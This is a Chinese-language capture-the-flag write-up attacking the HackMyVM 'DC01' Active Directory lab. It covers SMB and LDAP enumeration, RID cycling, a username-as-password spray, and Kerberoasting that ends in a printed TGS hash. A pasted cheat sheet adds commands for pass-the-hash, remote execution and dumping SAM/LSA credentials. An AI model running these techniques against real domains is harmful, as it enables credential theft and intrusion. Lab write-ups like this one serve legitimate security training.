---
date: 2024-11-27T17:15:15+08:00
title : 'HackMyVM-DC01'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ mkdir nmapscan;nmap -p- 192.168.31.40 -o nmapscan/ports
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
49664/tcp open  unknown
49667/tcp open  unknown
49679/tcp open  unknown
49706/tcp open  unknown
MAC Address: 08:00:27:B8:CC:B2 (Oracle VirtualBox virtual NIC)

$ nmap -sU --top-ports 25 192.168.31.40 -sV -o nmapscan/nmap_udp
PORT      STATE         SERVICE      VERSION
53/udp    open          domain       Simple DNS Plus
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
111/udp   open|filtered rpcbind
123/udp   open          ntp          NTP v3
135/udp   open|filtered msrpc
137/udp   open          netbios-ns   Microsoft Windows netbios-ns (Domain controller: SOUPEDECODE)
138/udp   open|filtered netbios-dgm
139/udp   open|filtered netbios-ssn
161/udp   open|filtered snmp
162/udp   open|filtered snmptrap
445/udp   open|filtered microsoft-ds
500/udp   open|filtered isakmp
514/udp   open|filtered syslog
520/udp   open|filtered route
631/udp   open|filtered ipp
998/udp   open|filtered puparp
1434/udp  open|filtered ms-sql-m
1701/udp  open|filtered L2TP
1900/udp  open|filtered upnp
4500/udp  open|filtered nat-t-ike
5353/udp  open|filtered zeroconf
49152/udp open|filtered unknown
49154/udp open|filtered unknown
MAC Address: 08:00:27:B8:CC:B2 (Oracle VirtualBox virtual NIC)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

$ nmap -sT -sV -O -sC -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49664,49667,49679,49706 192.168.31.40 -o nmapscan/nmap_tcp
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2024-11-28 00:17:06Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49679/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49706/tcp open  msrpc         Microsoft Windows RPC
MAC Address: 08:00:27:B8:CC:B2 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|11|2016 (95%)
OS CPE: cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (95%), Microsoft Windows 11 21H2 (91%), Microsoft Windows Server 2016 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2024-11-28T00:17:58
|_  start_date: N/A
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:b8:cc:b2 (Oracle VirtualBox virtual NIC)
|_clock-skew: 14h59m58s

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 97.85 seconds

$ nmap -Pn -sS --script=smb-protocols -p 445 192.168.31.40
$ nmap -Pn -sS --script=smb2-security-mode -p 445 192.168.31.40

$ enum4linux-ng -A 192.168.31.40 -C -oY enum-ng.txt
 ==========================
|    Target Information    |
 ==========================
[*] Target ........... 192.168.31.40
[*] Username ......... ''
[*] Random Username .. 'thlywinx'
[*] Password ......... ''
[*] Timeout .......... 5 second(s)

 ======================================
|    Listener Scan on 192.168.31.40    |
 ======================================
[*] Checking LDAP
[+] LDAP is accessible on 389/tcp
[*] Checking LDAPS
[+] LDAPS is accessible on 636/tcp
[*] Checking SMB
[+] SMB is accessible on 445/tcp
[*] Checking SMB over NetBIOS
[+] SMB over NetBIOS is accessible on 139/tcp

 =====================================================
|    Domain Information via LDAP for 192.168.31.40    |
 =====================================================
[*] Trying LDAP
[+] Appears to be root/parent DC
[+] Long domain name is: SOUPEDECODE.LOCAL

 ============================================================
|    NetBIOS Names and Workgroup/Domain for 192.168.31.40    |
 ============================================================
[+] Got domain/workgroup name: SOUPEDECODE
[+] Full NetBIOS names information:
- SOUPEDECODE     <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
- DC01            <00> -         B <ACTIVE>  Workstation Service
- SOUPEDECODE     <1c> - <GROUP> B <ACTIVE>  Domain Controllers
- DC01            <20> -         B <ACTIVE>  File Server Service
- SOUPEDECODE     <1b> -         B <ACTIVE>  Domain Master Browser
- MAC Address = 08-00-27-B8-CC-B2

 ==========================================
|    SMB Dialect Check on 192.168.31.40    |
 ==========================================
[*] Trying on 445/tcp
[+] Supported dialects and settings:
Supported dialects:
  SMB 1.0: false
  SMB 2.02: true
  SMB 2.1: true
  SMB 3.0: true
  SMB 3.1.1: true
Preferred dialect: SMB 3.0
SMB1 only: false
SMB signing required: true

 ============================================================
|    Domain Information via SMB session for 192.168.31.40    |
 ============================================================
[*] Enumerating via unauthenticated SMB session on 445/tcp
[+] Found domain information via SMB
NetBIOS computer name: DC01
NetBIOS domain name: SOUPEDECODE
DNS domain: SOUPEDECODE.LOCAL
FQDN: DC01.SOUPEDECODE.LOCAL
Derived membership: domain member
Derived domain: SOUPEDECODE

 ==========================================
|    RPC Session Check on 192.168.31.40    |
 ==========================================
[*] Check for null session
[-] Could not establish null session: STATUS_ACCESS_DENIED
[*] Check for random user
[+] Server allows session using username 'thlywinx', password ''
[H] Rerunning enumeration with user 'thlywinx' might give more results

 ================================================
|    OS Information via RPC for 192.168.31.40    |
 ================================================
[*] Enumerating via unauthenticated SMB session on 445/tcp
[+] Found OS information via SMB
[*] Enumerating via 'srvinfo'
[-] Skipping 'srvinfo' run, not possible with provided credentials
[+] After merging OS information we have the following result:
OS: Windows 10, Windows Server 2019, Windows Server 2016
OS version: '10.0'
OS release: ''
OS build: '20348'
Native OS: not supported
Native LAN manager: not supported
Platform id: null
Server type: null
Server type string: null

[!] Aborting remainder of tests, sessions are possible, but not with the provided credentials (see session check results)

Completed after 0.10 seconds

$ crackmapexec smb 192.168.31.40
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01)(domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)

[#Possible Credentials]
Username(s)
Common passwords
(blank)
(blank)
guest
(blank)
Administrator, admin
(blank), password, administrator, admin
arcserve
arcserve, backup
tivoli, tmersrvd        ti
voli, tmersrvd, admin
backupexec, backup
backupexec, backup, arcada
test, lab, demo
password, test, lab, demo

$ cat /etc/hosts
192.168.31.40   DC01.SOUPEDECODE.LOCAL

#Dump interesting information
enum4linux -a [-u "<username>" -p "<passwd>"] <IP>
enum4linux-ng -A [-u "<username>" -p "<passwd>"] <IP>
nmap --script "safe or smb-enum-*" -p 445 <IP>

#Connect to the rpc
rpcclient -U "" -N <IP> #No creds
rpcclient //machine.htb -U domain.local/USERNAME%754d87d42adabcca32bdb34a876cbffb  --pw-nt-hash
rpcclient -U "username%passwd" <IP> #With creds
#You can use querydispinfo and enumdomusers to query user information

#Dump user information
/usr/share/doc/python3-impacket/examples/samrdump.py -port 139 [[domain/]username[:password]@]<targetName or address>
/usr/share/doc/python3-impacket/examples/samrdump.py -port 445 [[domain/]username[:password]@]<targetName or address>

#Map possible RPC endpoints
/usr/share/doc/python3-impacket/examples/rpcdump.py -port 135 [[domain/]username[:password]@]<targetName or address>
/usr/share/doc/python3-impacket/examples/rpcdump.py -port 139 [[domain/]username[:password]@]<targetName or address>
/usr/share/doc/python3-impacket/examples/rpcdump.py -port 445 [[domain/]username[:password

smbclient --no-pass -L //<IP> # Null user
smbclient -U 'username[%passwd]' -L [--pw-nt-hash] //<IP> #If you omit the pwd, it will be prompted. With --pw-nt-hash, the pwd provided is the NT hash

smbmap -H <IP> [-P <PORT>] #Null user
smbmap -u "username" -p "password" -H <IP> [-P <PORT>] #Creds
smbmap -u "username" -p "<NT>:<LM>" -H <IP> [-P <PORT>] #Pass-the-Hash
smbmap -R -u "username" -p "password" -H <IP> [-P <PORT>] #Recursive list

crackmapexec smb <IP> -u '' -p '' --shares #Null user
crackmapexec smb <IP> -u 'username' -p 'password' --shares #Guest user
crackmapexec smb <IP> -u 'username' -H '<HASH>' --shares #Guest user

$ crackmapexec smb 192.168.31.40 -u '' -p '' --shares
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.40   445    DC01             [-] SOUPEDECODE.LOCAL\: STATUS_ACCESS_DENIED
SMB         192.168.31.40   445    DC01             [-] Error enumerating shares: Error occurs while reading from remote(104)

$ smbclient --no-pass -L 192.168.31.40

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        backup          Disk
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        SYSVOL          Disk      Logon server share
        Users           Disk
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 192.168.31.40 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available

$ crackmapexec smb 192.168.31.40 -u 'anonymous' -p '' --shares
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.40   445    DC01             [+] SOUPEDECODE.LOCAL\anonymous:
SMB         192.168.31.40   445    DC01             [+] Enumerated shares
SMB         192.168.31.40   445    DC01             Share           Permissions     Remark
SMB         192.168.31.40   445    DC01             -----           -----------     ------
SMB         192.168.31.40   445    DC01             ADMIN$                          Remote Admin
SMB         192.168.31.40   445    DC01             backup
SMB         192.168.31.40   445    DC01             C$                              Default share
SMB         192.168.31.40   445    DC01             IPC$            READ            Remote IPC
SMB         192.168.31.40   445    DC01             NETLOGON                        Logon server share
SMB         192.168.31.40   445    DC01             SYSVOL                          Logon server share
SMB         192.168.31.40   445    DC01             Users
```

LDAP（Lightweight Directory Access Protocol）是一种开放、跨平台的协议，主要用于访问和维护分布式目录信息服务（如用户信息、设备信息、权限等）。它通常用于集中式身份验证、用户管理以及授权控制。

使用任意域名（如 company.com）访问 LDAP 服务器，能够以匿名用户身份联系 LDAP 服务并提取信息

```text
https://swarm.ptsecurity.com/exploiting-arbitrary-object-instantiations/


$ nmap -Pn -sS --script=ldap-rootdse -p 389 192.168.31.40
PORT    STATE SERVICE
389/tcp open  ldap
| ldap-rootdse:
| LDAP Results
|   <ROOT>
|       domainFunctionality: 7
|       forestFunctionality: 7
|       domainControllerFunctionality: 7
|       rootDomainNamingContext: DC=SOUPEDECODE,DC=LOCAL
|       ldapServiceName: SOUPEDECODE.LOCAL:dc01$@SOUPEDECODE.LOCAL
|       isGlobalCatalogReady: TRUE
|       supportedSASLMechanisms: GSSAPI
|       supportedSASLMechanisms: GSS-SPNEGO
|       supportedSASLMechanisms: EXTERNAL
|       supportedSASLMechanisms: DIGEST-MD5
|       supportedLDAPVersion: 3
|       supportedLDAPVersion: 2
|       supportedLDAPPolicies: MaxPoolThreads
|       supportedLDAPPolicies: MaxPercentDirSyncRequests
|       supportedLDAPPolicies: MaxDatagramRecv
|       supportedLDAPPolicies: MaxReceiveBuffer
|       supportedLDAPPolicies: InitRecvTimeout
|       supportedLDAPPolicies: MaxConnections
|       supportedLDAPPolicies: MaxConnIdleTime
|       supportedLDAPPolicies: MaxPageSize
|       supportedLDAPPolicies: MaxBatchReturnMessages
|       supportedLDAPPolicies: MaxQueryDuration
|       supportedLDAPPolicies: MaxDirSyncDuration
|       supportedLDAPPolicies: MaxTempTableSize
|       supportedLDAPPolicies: MaxResultSetSize
|       supportedLDAPPolicies: MinResultSets
|       supportedLDAPPolicies: MaxResultSetsPerConn
|       supportedLDAPPolicies: MaxNotificationPerConn
|       supportedLDAPPolicies: MaxValRange
|       supportedLDAPPolicies: MaxValRangeTransitive
|       supportedLDAPPolicies: ThreadMemoryLimit
|       supportedLDAPPolicies: SystemMemoryLimitPercent
|       supportedControl: 1.2.840.113556.1.4.319
|       supportedControl: 1.2.840.113556.1.4.801
|       supportedControl: 1.2.840.113556.1.4.473
|       supportedControl: 1.2.840.113556.1.4.528
|       supportedControl: 1.2.840.113556.1.4.417
|       supportedControl: 1.2.840.113556.1.4.619
|       supportedControl: 1.2.840.113556.1.4.841
|       supportedControl: 1.2.840.113556.1.4.529
|       supportedControl: 1.2.840.113556.1.4.805
|       supportedControl: 1.2.840.113556.1.4.521
|       supportedControl: 1.2.840.113556.1.4.970
|       supportedControl: 1.2.840.113556.1.4.1338
|       supportedControl: 1.2.840.113556.1.4.474
|       supportedControl: 1.2.840.113556.1.4.1339
|       supportedControl: 1.2.840.113556.1.4.1340
|       supportedControl: 1.2.840.113556.1.4.1413
|       supportedControl: 2.16.840.1.113730.3.4.9
|       supportedControl: 2.16.840.1.113730.3.4.10
|       supportedControl: 1.2.840.113556.1.4.1504
|       supportedControl: 1.2.840.113556.1.4.1852
|       supportedControl: 1.2.840.113556.1.4.802
|       supportedControl: 1.2.840.113556.1.4.1907
|       supportedControl: 1.2.840.113556.1.4.1948
|       supportedControl: 1.2.840.113556.1.4.1974
|       supportedControl: 1.2.840.113556.1.4.1341
|       supportedControl: 1.2.840.113556.1.4.2026
|       supportedControl: 1.2.840.113556.1.4.2064
|       supportedControl: 1.2.840.113556.1.4.2065
|       supportedControl: 1.2.840.113556.1.4.2066
|       supportedControl: 1.2.840.113556.1.4.2090
|       supportedControl: 1.2.840.113556.1.4.2205
|       supportedControl: 1.2.840.113556.1.4.2204
|       supportedControl: 1.2.840.113556.1.4.2206
|       supportedControl: 1.2.840.113556.1.4.2211
|       supportedControl: 1.2.840.113556.1.4.2239
|       supportedControl: 1.2.840.113556.1.4.2255
|       supportedControl: 1.2.840.113556.1.4.2256
|       supportedControl: 1.2.840.113556.1.4.2309
|       supportedControl: 1.2.840.113556.1.4.2330
|       supportedControl: 1.2.840.113556.1.4.2354
|       supportedCapabilities: 1.2.840.113556.1.4.800
|       supportedCapabilities: 1.2.840.113556.1.4.1670
|       supportedCapabilities: 1.2.840.113556.1.4.1791
|       supportedCapabilities: 1.2.840.113556.1.4.1935
|       supportedCapabilities: 1.2.840.113556.1.4.2080
|       supportedCapabilities: 1.2.840.113556.1.4.2237
|       subschemaSubentry: CN=Aggregate,CN=Schema,CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
|       serverName: CN=DC01,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
|       schemaNamingContext: CN=Schema,CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
|       namingContexts: DC=SOUPEDECODE,DC=LOCAL
|       namingContexts: CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
|       namingContexts: CN=Schema,CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
|       namingContexts: DC=DomainDnsZones,DC=SOUPEDECODE,DC=LOCAL
|       namingContexts: DC=ForestDnsZones,DC=SOUPEDECODE,DC=LOCAL
|       isSynchronized: TRUE
|       highestCommittedUSN: 167961
|       dsServiceName: CN=NTDS Settings,CN=DC01,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
|       dnsHostName: DC01.SOUPEDECODE.LOCAL
|       defaultNamingContext: DC=SOUPEDECODE,DC=LOCAL
|       currentTime: 20241128054828.0Z
|_      configurationNamingContext: CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
MAC Address: 08:00:27:B8:CC:B2 (Oracle VirtualBox virtual NIC)
Service Info: Host: DC01; OS: Windows

crackmapexec smb 10.10.10.10 --users [-u <username> -p <password>]
crackmapexec smb 10.10.10.10 --groups [-u <username> -p <password>]
crackmapexec smb 10.10.10.10 --groups --loggedon-users [-u <username> -p <password>]

ldapsearch -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "(&(objectclass=user))" -h 10.10.10.10 | grep -i samaccountname: | cut -f 2 -d " "

rpcclient -U "" -N 10.10.10.10
enumdomusers
enumdomgroups
```

[#Execute 命令]

crackmapexec 可以执行滥用 mmcexec、smbexec、atexec、wmiexec 作为默认方法的任何命令。您可以指示您希望使用 parameter 的选项 ：--exec-method

```text
crackmapexec smb 192.168.10.11 -u Administrator -p 'P@ssw0rd' -X '$PSVersionTable' #Execute Powershell
crackmapexec smb 192.168.10.11 -u Administrator -p 'P@ssw0rd' -x whoami #Excute cmd
crackmapexec smb 192.168.10.11 -u Administrator -H <NTHASH> -x whoami #Pass-the-Hash
# Using --exec-method {mmcexec,smbexec,atexec,wmiexec}

crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --sam #Dump SAM
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --lsa #Dump LSASS in memmory hashes
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --sessions #Get sessions (
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --loggedon-users #Get logged-on users
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --disks #Enumerate the disks
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --users #Enumerate users
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --groups # Enumerate groups
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --local-groups # Enumerate local groups
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --pass-pol #Get password policy
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -p 'password' --rid-brute #RID brute
crackmapexec smb <IP> -d <DOMAIN> -u Administrator -H <HASH> #Pass-The-Hash

# Anonymous logon
# 20000: Maximum RID to be cycled
impacket-lookupsid example.local/anonymous@<target-ip> 20000 -no-pass
impacket-lookupsid example.local/guest@<target-ip> 20000 -no-pass
impacket-lookupsid example.local/guest@<target-ip> 20000
# Specify user
impacket-lookupsid example.local/user@<target-ip> 20000 -hashes <lmhash>:<nthash>
impacket-lookupsid example.local/user@<target-ip> 20000

# USEFUL COMMAND
# This command extract usernames. It's useful for further enumeration which uses usernames.
# Replace the following keywords:
#  - `example.com` => Target domain
#  - `10.0.0.1`    => Target IP
#  - `DOMAIN`      => Target domain name
impacket-lookupsid example.com/guest@10.0.0.1 20000 -no-pass > tmp.txt | cat tmp.txt | grep SidTypeUser | cut -d ' ' -f 2 | sed 's/DOMAIN\\//g' | sort -u > users.txt && rm tmp.txt


$ impacket-lookupsid -no-pass 'SOUPEDECODE.LOCAL/anonymous@192.168.31.40' > out.txt
$ cat out.txt| grep SidTypeUser| awk '{print $2}'| cut -d '\' -f2 | cut -d ' ' -f1 | tee domain_users.txt
Administrator
Guest
krbtgt
DC01$
bmark0
otara1
kleo2
eyara3
pquinn4
jharper5
bxenia6
gmona7
oaaron8
pleo9
evictor10
wreed11
bgavin12
ndelia13
...
```

--no-bruteforce 这个参数只会一个对应一个的爆破

```text
$ crackmapexec smb 192.168.31.40 -u domain_users.txt -p domain_users.txt --continue-on-success -no-bruteforce
SMB         192.168.31.40   445    DC01             [+] SOUPEDECODE.LOCAL\ybob317:ybob317

$ crackmapexec smb 192.168.31.40 -u 'ybob317' -p 'ybob317' --shares
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.40   445    DC01             [+] SOUPEDECODE.LOCAL\ybob317:ybob317
SMB         192.168.31.40   445    DC01             [+] Enumerated shares
SMB         192.168.31.40   445    DC01             Share           Permissions     Remark
SMB         192.168.31.40   445    DC01             -----           -----------     ------
SMB         192.168.31.40   445    DC01             ADMIN$                          Remote Admin
SMB         192.168.31.40   445    DC01             backup
SMB         192.168.31.40   445    DC01             C$                              Default share
SMB         192.168.31.40   445    DC01             IPC$            READ            Remote IPC
SMB         192.168.31.40   445    DC01             NETLOGON        READ            Logon server share
SMB         192.168.31.40   445    DC01             SYSVOL          READ            Logon server share
SMB         192.168.31.40   445    DC01             Users           READ


$ smbclient -U 'ybob317' --password 'ybob317' //192.168.31.40/Users
Try "help" to get a list of possible commands.
smb: \>

smb: \ybob317\Desktop\> get user.txt
getting file \ybob317\Desktop\user.txt of size 32 as user.txt (2.6 KiloBytes/sec) (average 2.6 KiloBytes/sec)
smb: \ybob317\Desktop\> exit

$ cat user.txt
6bab1f09a7403980bfeb4c2b412be47b

$ impacket-GetADUsers -all -dc-ip 192.168.31.40 'SOUPEDECODE.LOCAL/ybob317:ybob317'
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Querying 192.168.31.40 for information about domain.
Name                  Email                           PasswordLastSet      LastLogon
--------------------  ------------------------------  -------------------  -------------------
Administrator                                         2024-07-04 18:38:33.872408  2024-07-04 18:39:31.515256
Guest                                                 2024-06-17 13:11:34.147233  2024-07-03 19:32:45.867203
krbtgt                                                2024-06-15 15:25:27.523044  <never>
bmark0                bmark0@soupedecode.local        2024-06-15 16:04:35.007382  <never>
otara1                otara1@soupedecode.local        2024-06-15 16:04:35.106437  <never>
kleo2                 kleo2@soupedecode.local         2024-06-15 16:04:35.158848  <never>
eyara3                eyara3@soupedecode.local        2024-06-15 16:04:35.215641  <never>
...
jiris25               jiris25@soupedecode.local       2024-06-15 16:04:36.428060  <never>
colivia26             colivia26@soupedecode.local     2024-06-15 16:04:36.466109  <never>
pyvonne27             pyvonne27@soupedecode.local     2024-06-15 16:04:36.514599  <never>
zfrank28              zfrank28@soupedecode.local      2024-06-15 16:04:36.568360  <never>
ybob317               ybob317@soupedecode.local       2024-06-17 13:21:08.686946  2024-07-04 17:49:57.690575
file_svc              file_svc@soupedecode.local      2024-06-17 13:32:23.726085  <never>
charlie               charlie@soupedecode.local       2024-06-15 16:04:36.722967  <never>
qethan32              qethan32@soupedecode.local      2024-06-15 16:04:36.767675  <never>
...
monitoring_svc                                        2024-06-17 13:29:18.511871  <never>
admin                                                 2024-07-04 18:46:46.212603  2024-07-04 18:35:32.779509

# Metasploit framework
msf> use auxiliary/gather/get_user_spns
# Impacket
GetUserSPNs.py -request -dc-ip <DC_IP> <DOMAIN.FULL>/<USERNAME> -outputfile hashes.kerberoast # Password will be prompted
GetUserSPNs.py -request -dc-ip <DC_IP> -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USERNAME> -outputfile hashes.kerberoast
# kerberoast: https://github.com/skelsec/kerberoast
kerberoast ldap spn 'ldap+ntlm-password://<DOMAIN.FULL>\<USERNAME>:<PASSWORD>@<DC_IP>' -o kerberoastable # 1. Enumerate kerberoastable users
kerberoast spnroast 'kerberos+password:
```

从你的 impacket-GetUserSPNs 和其他命令输出中，我们可以看到一些关键点和提示信息。以下是对结果的分析：

1. 获取服务主体名称（SPN）

你使用的命令 impacket-GetUserSPNs 是用于从域控制器获取特定用户的 Kerberos 服务主体名称（SPNs）。这些 SPNs 通常与域内的服务（如 HTTP、FTP、Web 等）绑定，并可用于后续攻击（如 Kerberos 票证请求等）。

在你的输出中，file_svc、firewall_svc、backup_svc 等是列出的服务主体名称。通常，SPNs 可以暴露出与某些服务相关的帐户信息，可能用于进一步的提权或攻击。

2. Kerberos 时间错误（KRB_AP_ERR_SKEW）

错误 KRB_AP_ERR_SKEW 表示 Kerberos 会话出现了时间差异问题。Kerberos 认证协议要求客户端和服务器的时间同步，通常要求不超过 5 分钟的时

间差。如果时间差异过大，Kerberos 认证就会失败。

你使用了 ntpdate 命令来同步系统时间到域控制器（192.168.56.128），时间已成功同步。这样可以解决 KRB_AP_ERR_SKEW 错误。

3. Kerberos 请求的成功

一旦时间同步成功，你重新运行了 impacket-GetUserSPNs，并成功生成了与 SPNs 相关的 Kerberos 服务票证（TGS）。例如：

```text
autoit
code
preview
run
1$krb5tgs$23$*file_svc$SOUPEDECODE.LOCAL$SOUPEDECODE.LOCAL/file_svc*$9da2eb1ac6753a95a87d415564754be4...
```

这意味着你成功获取了服务票证，可以尝试利用这些票证进行攻击，例如 Kerberos 票证重放、Pass-the-Ticket（PTT）攻击等。

```text
$ impacket-GetUserSPNs -dc-ip 192.168.31.40 'SOUPEDECODE.LOCAL/ybob317:ybob317'
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

ServicePrincipalName    Name            MemberOf  PasswordLastSet             LastLogon  Delegation
----------------------  --------------  --------  --------------------------  ---------  ----------
FTP/FileServer          file_svc                  2024-06-17 13:32:23.726085  <never>
FW/ProxyServer          firewall_svc              2024-06-17 13:28:32.710125  <never>
HTTP/BackupServer       backup_svc                2024-06-17 13:28:49.476511  <never>
HTTP/WebServer          web_svc                   2024-06-17 13:29:04.569417  <never>
HTTPS/MonitoringServer  monitoring_svc            2024-06-17 13:29:18.511871  <never>


$ impacket-GetUserSPNs -dc-ip 192.168.31.40 'SOUPEDECODE.LOCAL/ybob317:ybob317' -request
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

ServicePrincipalName    Name            MemberOf  PasswordLastSet             LastLogon  Delegation
----------------------  --------------  --------  --------------------------  ---------  ----------
FTP/FileServer          file_svc                  2024-06-17 13:32:23.726085  <never>
FW/ProxyServer          firewall_svc              2024-06-17 13:28:32.710125  <never>
HTTP/BackupServer       backup_svc                2024-06-17 13:28:49.476511  <never>
HTTP/WebServer          web_svc                   2024-06-17 13:29:04.569417  <never>
HTTPS/MonitoringServer  monitoring_svc            2024-06-17 13:29:18.511871  <never>



[-] CCache file is not found. Skipping...
[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)

$ sudo ntpdate 192.168.31.40
2024-11-28 01:24:28.465222 (-0500) +57597.684067 +/- 0.000526 192.168.31.40 s1 no-leap
CLOCK: time stepped by 57597.684067

$ impacket-GetUserSPNs -dc-ip 192.168.31.40 'SOUPEDECODE.LOCAL/ybob317:ybob317' -request
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

ServicePrincipalName    Name            MemberOf  PasswordLastSet             LastLogon  Delegation
----------------------  --------------  --------  --------------------------  ---------  ----------
FTP/FileServer          file_svc                  2024-06-17 13:32:23.726085  <never>
FW/ProxyServer          firewall_svc              2024-06-17 13:28:32.710125  <never>
HTTP/BackupServer       backup_svc                2024-06-17 13:28:49.476511  <never>
HTTP/WebServer          web_svc                   2024-06-17 13:29:04.569417  <never>
HTTPS/MonitoringServer  monitoring_svc            2024-06-17 13:29:18.511871  <never>



[-] CCache file is not found. Skipping...
$krb5tgs$23$*file_svc$SOUPEDECODE.LOCAL$SOUPEDECODE.LOCAL/file_svc*$07882084e59fd9c44901d4d402a16434$1038b42aa6b9e63997956ebd1b599378416d1ed53b5f9970891382eca3bc4533ba543c4812a908bc610869307f174fabf53ec6a7650b9976acf6578fe47b661b10a4aed7922d44ebc49388380785347a315263eb93a4d14c0ae7af52552071ffa436bf0107e458cda35e9e9da47f64d4b818a5d11e89ff1b0e1a1a42d68833bc30082cb1ced9f30d854d51a82fb1946b7c585fbcb9591cbbc8052cb1b7cc38926611d227ac2af2db042baba8ad5f95bea44a04817a5c5574145c5950b2dba9b265adc9a4fb555903ea22fdc7a069abad2fb72c58f92fbd1062ddfbbe1857f960325a0513b91ace91edb01e8cbb471d94fa462e32e349eeea060d72fd2e4842f26dd1614efff82e04b605ed881a2cdb1b7506e4058fe5a2b57ad2928020cbd3312054683d111857ef35eebcd4d81ec14ba6f1271f2b15df55f1dc617b68eaf94f6271c2b70bd53a9783af02895d6b097f55dd75295cc635d1f372d74210c3e12b7b10938ae521af687ed4e9adaaa77fb283b4467870554a7bf1c9df4edc9c03c7dd6d1452613e8aa7fd2c429ae34c9c23c9cf8719f2ef6f200a28cb3eb6d91843a3c4aff36a52692963d564507949a506be585ee0404034c625b25ad4d7c6e977028b7baf87ce6c9f9f58e89a208226f4cfd294f0c29652f6015e9f5bea80924b1b1887c023afd23621f394e8b4a904d509f07eb8a7922b17b2cdd69401a2abb91b2cfa3fdd23f3cac3746cd607897b965612d8ec05676c472f3f797e8966cdb43b9a3e744bc4455c77cce1adc7c09acb9a83972f9d1861a4dce908bc56aca65480d23d48596c118b1389cd14108c7306a3f07f099cd469a737d608bf600756f02abbb02e8ecdd45e5061eaa92ba47102c9ff3955a38a553593c11bd789f5efaf5a4cc24f96a083c4b1bc30763a42376274fe9b604c0b6c8859e838d0277b9b8a3570148b841d348a04f8e008f0f93f080d9c1c15902c3b54b30426dffb4bcc3003c2ccc84080f3334b0989e89432551ddd8fd0e9c748742ecf921e99e65bfa54dc97ceecfca02aa4cef1